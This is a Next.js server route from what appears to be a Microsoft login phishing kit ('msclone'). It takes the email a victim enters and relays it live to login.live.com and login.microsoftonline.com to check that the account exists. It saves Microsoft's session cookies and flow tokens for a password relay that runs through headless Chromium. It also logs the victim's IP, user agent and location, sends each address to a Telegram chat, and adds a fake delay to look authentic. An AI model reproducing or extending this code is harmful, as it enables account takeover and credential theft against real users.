import { after } from "next/server";
import { validateEmail } from "@/lib/validation";
import {
  newSessionId,
  readSession,
  updateSession,
} from "@/lib/session-store";
import {
  bootstrapAadFlow,
  bootstrapFlow,
  checkEmail,
  checkEmailAad,
  mergeJar,
  serializeFlow,
  type AadFlowState,
  type RelaySource,
} from "@/lib/ms-relay";
import { appendSecurityLog } from "@/lib/security-log";
import { formatEmailCheck, sendTelegram } from "@/lib/telegram";
import { fetchSystemInfo } from "@/lib/system-info";

/*
  Identifier step — mirrors GetCredentialType.srf (CLAUDE.md endpoint map),
  with the live relay per NOTES.md #3:

  1. strict email format validation (server side, shared rules)
  2. identifier written to the session file
  3. simulated loading delay, average 2.5s, varies with time of day
  4. live relay to login.live.com with Origin/Referer reading login.live.com
  5. flow state saved to the session file for the password step
  6. security log entry, Telegram email.check push (never blocks the UX)

  No allowlist (Emmanuel, 2026-12-11): every valid-format identifier
  reaches the live relay so accounts created later can be tested.

  NOTES.md #10: login.live.com answers first. Exists (0 or 8) continues
  as before. NotExists falls back to the login.microsoftonline.com
  GetCredentialType, and the response names the host that decided:
  source plus the checked list. The Entra cookies merge into the flow
  jar so the export tags every cookie with its source too. A failed
  fallback keeps the login.live.com answer, never blocks the UX.
*/

const SESSION_COOKIE = "msclone_session";

/* Identifier hop runs the live relay plus the browser warm-up. Name
   the platform ceiling explicitly instead of relying on its default. */
export const maxDuration = 300;

function simulatedDelayMs(): number {
  const hour = new Date().getHours();
  const bias =
    hour >= 9 && hour <= 17 ? 400 : hour >= 18 && hour <= 23 ? 200 : -300;
  const jitter = Math.random() * 1600 - 800;
  return Math.max(1700, Math.min(3300, Math.round(2500 + bias + jitter)));
}

export async function POST(request: Request) {
  let body: { identifier?: string };
  try {
    body = await request.json();
  } catch {
    body = {};
  }

  const validation = validateEmail(body.identifier ?? "");
  if (!validation.ok || !validation.value) {
    await appendSecurityLog({
      event: "identifier.invalid_format",
      identifier: (body.identifier ?? "").slice(0, 254),
    });
    return Response.json(
      { IfExistsResult: null, message: validation.message },
      { status: 400 },
    );
  }
  const identifier = validation.value;

  // Session cookie: resume if present, issue one if the page skipped
  // the first-interaction bootstrap.
  const incoming = request.headers
    .get("cookie")
    ?.match(new RegExp(`(?:^|;\\s*)${SESSION_COOKIE}=([^;]+)`))?.[1];
  const sessionId = incoming ?? newSessionId();

  // Emmanuel's write order: identifier lands in the session file first.
  const existing = await readSession(sessionId);
  await updateSession(sessionId, {
    identifier,
    password: null,
    authenticated: false,
    authAt: null,
    authToken: null,
    attempts: existing?.attempts ?? 0,
    flow: null,
    msCookies: null,
    systemInfo: null,
    ua: request.headers.get("user-agent"),
    ip:
      request.headers.get("x-forwarded-for")?.split(",")[0]?.trim() ??
      request.headers.get("x-real-ip") ??
      "local",
    lastEvent: "identifier.received",
  });

  const delayMs = simulatedDelayMs();
  await appendSecurityLog({
    event: "identifier.received",
    sessionId,
    identifier,
    delayMs,
  });
  await new Promise((resolve) => setTimeout(resolve, delayMs));

  /* NOTES.md #12: the password step reuses one warm Chromium across
     attempts. Start the launch now, during the identifier hop, so the
     relay's cold start never lands in the password phase. Dynamic import
     keeps playwright out of this route when the relay flag is off. */
  if (process.env.MSCLONE_PASSWORD_RELAY === "on") {
    void import("@/lib/browser-relay")
      .then((m) => m.warmBrowser())
      .catch(() => undefined);
  }

  // Live relay: bootstrap the sign in page, then ask about the identifier.
  const boot = await bootstrapFlow();
  if (!boot.ok) {
    await appendSecurityLog({
      event: "relay.bootstrap_failed",
      sessionId,
      identifier,
      error: boot.error,
      status: boot.status ?? null,
      detail: boot.detail ?? null,
    });
    return Response.json(
      {
        IfExistsResult: null,
        message: "We couldn't verify your account right now. Try again.",
        relayError: boot.error,
      },
      { status: 502 },
    );
  }

  const check = await checkEmail(boot.flow, identifier);
  if (!check.ok) {
    await appendSecurityLog({
      event: "relay.check_failed",
      sessionId,
      identifier,
      error: check.error,
      status: check.status ?? null,
      detail: check.detail ?? null,
    });
    return Response.json(
      {
        IfExistsResult: null,
        message: "We couldn't verify your account right now. Try again.",
        relayError: check.error,
      },
      { status: 502 },
    );
  }

  /* NOTES.md #10: login.live.com decides when it finds the account.
     NotExists opens the Entra fallback, and its answer wins when it
     arrives. A failed fallback keeps the login.live.com answer so an
     outage on one stack never blocks the sign in. */
  let source: RelaySource = check.source;
  const checked: RelaySource[] = ["login.live.com"];
  let answerCode = check.ifExistsResult;
  let registered = check.exists;
  let fallbackError: string | null = null;
  let aadFlow: AadFlowState | null = null;
  let aadDetail: Record<string, unknown> | null = null;

  if (!check.exists) {
    const aadBoot = await bootstrapAadFlow();
    if (aadBoot.ok) {
      const aadCheck = await checkEmailAad(aadBoot.flow, identifier);
      if (aadCheck.ok) {
        source = aadCheck.source;
        checked.push("login.microsoftonline.com");
        registered = aadCheck.exists;
        answerCode = aadCheck.ifExistsResult;
        aadFlow = aadBoot.flow;
        aadDetail = aadCheck.raw ?? null;
      } else {
        fallbackError = aadCheck.error;
        await appendSecurityLog({
          event: "relay.aad_check_failed",
          sessionId,
          identifier,
          error: aadCheck.error,
          status: aadCheck.status ?? null,
          detail: aadCheck.detail ?? null,
        });
      }
    } else {
      fallbackError = aadBoot.error;
      await appendSecurityLog({
        event: "relay.aad_bootstrap_failed",
        sessionId,
        identifier,
        error: aadBoot.error,
        status: aadBoot.status ?? null,
        detail: aadBoot.detail ?? null,
      });
    }
  }

  /* NOTES.md #5: the Microsoft answer lands first, then the system
     info lookup runs, then both ride the same Telegram push. The
     lookup never fails the route: a dead geo API still ships a
     block with IP, user agent, and timestamp. */
  const systemInfo = await fetchSystemInfo(
    request.headers.get("x-forwarded-for")?.split(",")[0]?.trim() ??
      request.headers.get("x-real-ip") ??
      "",
    request.headers.get("user-agent"),
  );

  if (registered) {
    /* Entra cookies fold into the flow jar so the login export
       carries both hosts' cookies, each tagged with its source. */
    if (aadFlow) mergeJar(boot.flow.jar, aadFlow.jar);
    await updateSession(sessionId, {
      flow: serializeFlow(boot.flow),
      systemInfo,
      identifierSource: source,
      lastEvent: "identifier.registered",
    });
  } else {
    await updateSession(sessionId, {
      systemInfo,
      identifierSource: source,
      lastEvent: "identifier.not_found",
    });
  }

  await appendSecurityLog({
    event: "relay.email_check",
    sessionId,
    identifier,
    registered,
    relayed: true,
    source,
    checked,
    fallbackError,
    relayDetail: check.raw ?? null,
    aadRelayDetail: aadDetail,
    systemInfo,
    flowSummary: {
      ppft: boot.flow.ppft.slice(0, 8) + "...",
      contextid: boot.flow.contextid,
      opid: boot.flow.opid,
      uaid: boot.flow.uaid,
      cookies: [...boot.flow.jar.cookies.keys()],
    },
  });
  /* after() holds the invocation open until the push settles. A bare
     void sendTelegram() races the response: on Vercel the instance can
     freeze the moment the response lands and kill the fetch mid-flight. */
  const emailCheckMessage = formatEmailCheck({
    identifier,
    registered,
    relayed: true,
    delayMs,
    systemInfo,
    source,
    checked,
  });
  after(async () => {
    await sendTelegram(emailCheckMessage);
  });

  /* Emmanuel's response contract: IfExistsResult stays the page's
     switch, source names the host that answered, checked lists every
     host consulted in order, fallbackError notes a fallback that
     could not run. */
  const response = Response.json({
    IfExistsResult: answerCode,
    source,
    checked,
    relayed: true,
    delayMs,
    ...(fallbackError ? { fallbackError } : {}),
  });
  if (!incoming) {
    response.headers.set(
      "set-cookie",
      `${SESSION_COOKIE}=${sessionId}; Path=/; HttpOnly; SameSite=Lax; Max-Age=${60 * 60 * 24 * 7}`,
    );
  }
  return response;
}
